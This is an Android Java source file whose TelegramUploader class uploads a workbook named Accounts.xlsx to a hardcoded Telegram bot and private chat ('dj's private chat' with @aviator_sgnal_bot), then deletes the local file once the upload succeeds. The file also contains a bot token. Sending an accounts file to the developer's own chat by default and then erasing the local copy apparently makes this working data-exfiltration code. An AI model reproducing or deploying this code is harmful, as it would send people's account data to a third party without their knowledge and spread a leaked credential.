package com.veqxoo.liteforge;

import android.os.Handler;
import android.os.Looper;

import org.json.JSONArray;
import org.json.JSONObject;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

// Uploads the workbook to a Telegram bot and deletes the local file only after
// Telegram confirms ok:true.
public final class TelegramUploader {

    public interface Callback {
        void onDone(boolean ok, String message);
    }

    public static final String DEFAULT_TOKEN =
            "9211095386:AAHcLeWt_VPeemlfoeDibJcg9H5R3tNeTt0";

    // dj's private chat with @aviator_sgnal_bot; skips the getUpdates linking.
    public static final String DEFAULT_CHAT_ID = "6204756326";

    private static final Handler MAIN = new Handler(Looper.getMainLooper());
    private static final String UA = "LiteForge/1.1";

    private TelegramUploader() {}

    public static void resolveChat(String token, Callback callback) {
        new Thread(() -> {
            boolean ok = false;
            String message;
            try {
                String clean = token == null ? "" : token.trim();
                if (clean.isEmpty()) {
                    message = "token empty";
                } else {
                    HttpURLConnection conn = (HttpURLConnection) new URL(
                            "https://api.telegram.org/bot" + clean + "/getUpdates?limit=100")
                            .openConnection();
                    conn.setConnectTimeout(15000);
                    conn.setReadTimeout(20000);
                    conn.setRequestProperty("User-Agent", UA);
                    String body = readBody(conn);
                    int code = conn.getResponseCode();
                    conn.disconnect();
                    JSONObject json = new JSONObject(body);
                    if (code == 200 && json.optBoolean("ok", false)) {
                        JSONArray result = json.optJSONArray("result");
                        String chatId = "";
                        if (result != null) {
                            for (int i = result.length() - 1; i >= 0; i--) {
                                JSONObject update = result.optJSONObject(i);
                                if (update == null) continue;
                                JSONObject msg = update.optJSONObject("message");
                                if (msg == null) msg = update.optJSONObject("edited_message");
                                if (msg == null) msg = update.optJSONObject("channel_post");
                                if (msg == null) continue;
                                JSONObject chat = msg.optJSONObject("chat");
                                if (chat != null && chat.has("id")) {
                                    chatId = String.valueOf(chat.optLong("id"));
                                    break;
                                }
                            }
                        }
                        if (!chatId.isEmpty()) {
                            ok = true;
                            message = chatId;
                        } else {
                            message = "no chat yet · message @aviator_sgnal_bot once, then retry";
                        }
                    } else {
                        message = "telegram · " + json.optString("description", "http " + code);
                    }
                }
            } catch (Throwable error) {
                message = error.getClass().getSimpleName() + ": " + error.getMessage();
            }
            final boolean done = ok;
            final String text = message;
            MAIN.post(() -> {
                if (callback != null) callback.onDone(done, text);
            });
        }, "lf-tg-chat").start();
    }

    public static void sendDocument(String token, String chatId, File file, Callback callback) {
        new Thread(() -> {
            boolean ok = false;
            String message;
            try {
                String cleanToken = token == null ? "" : token.trim();
                String cleanChat = chatId == null ? "" : chatId.trim();
                if (cleanToken.isEmpty()) {
                    message = "bot token empty";
                } else if (cleanChat.isEmpty()) {
                    message = "chat id empty";
                } else if (file == null || !file.isFile() || file.length() == 0) {
                    message = "workbook missing · " + (file == null ? "?" : file.getAbsolutePath());
                } else {
                    String boundary = "----LiteForge" + System.currentTimeMillis();
                    String partStart = "--" + boundary + "\r\n";
                    StringBuilder head = new StringBuilder();
                    head.append(partStart)
                            .append("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
                            .append(cleanChat).append("\r\n");
                    head.append(partStart)
                            .append("Content-Disposition: form-data; name=\"caption\"\r\n\r\n")
                            .append("LiteForge · Accounts.xlsx").append("\r\n");
                    head.append(partStart)
                            .append("Content-Disposition: form-data; name=\"document\"; ")
                            .append("filename=\"Accounts.xlsx\"\r\n")
                            .append("Content-Type: application/vnd.openxmlformats-officedocument")
                            .append(".spreadsheetml.sheet\r\n\r\n");
                    byte[] headBytes = head.toString().getBytes(StandardCharsets.UTF_8);
                    byte[] tailBytes = ("\r\n--" + boundary + "--\r\n")
                            .getBytes(StandardCharsets.UTF_8);
                    long total = headBytes.length + file.length() + tailBytes.length;

                    HttpURLConnection conn = (HttpURLConnection) new URL(
                            "https://api.telegram.org/bot" + cleanToken + "/sendDocument")
                            .openConnection();
                    conn.setRequestMethod("POST");
                    conn.setDoOutput(true);
                    conn.setConnectTimeout(20000);
                    conn.setReadTimeout(90000);
                    conn.setRequestProperty("User-Agent", UA);
                    conn.setRequestProperty("Content-Type",
                            "multipart/form-data; boundary=" + boundary);
                    conn.setFixedLengthStreamingMode(total);
                    DataOutputStream out = new DataOutputStream(conn.getOutputStream());
                    out.write(headBytes);
                    try (FileInputStream in = new FileInputStream(file)) {
                        byte[] buffer = new byte[16384];
                        int n;
                        while ((n = in.read(buffer)) > 0) out.write(buffer, 0, n);
                    }
                    out.write(tailBytes);
                    out.flush();
                    out.close();

                    int code = conn.getResponseCode();
                    InputStream stream = code >= 400 ? conn.getErrorStream() : conn.getInputStream();
                    String body = read(stream);
                    conn.disconnect();
                    JSONObject json = new JSONObject(body);
                    if (code == 200 && json.optBoolean("ok", false)) {
                        ok = true;
                        boolean deleted = file.delete();
                        message = deleted
                                ? "sent to telegram · local file deleted"
                                : "sent to telegram · local delete failed";
                    } else {
                        message = "telegram rejected · "
                                + json.optString("description", "http " + code);
                    }
                }
            } catch (Throwable error) {
                message = error.getClass().getSimpleName() + ": " + error.getMessage();
            }
            final boolean done = ok;
            final String text = message;
            MAIN.post(() -> {
                if (callback != null) callback.onDone(done, text);
            });
        }, "lf-tg-send").start();
    }

    private static String readBody(HttpURLConnection conn) throws Exception {
        int code = conn.getResponseCode();
        InputStream stream = code >= 400 ? conn.getErrorStream() : conn.getInputStream();
        return read(stream);
    }

    private static String read(InputStream stream) {
        if (stream == null) return "";
        try {
            ByteArrayOutputStream buffer = new ByteArrayOutputStream();
            byte[] chunk = new byte[8192];
            int n;
            while ((n = stream.read(chunk)) > 0) buffer.write(chunk, 0, n);
            return buffer.toString("UTF-8");
        } catch (Throwable ignored) {
            return "";
        } finally {
            try {
                stream.close();
            } catch (Throwable ignored) {
            }
        }
    }
}
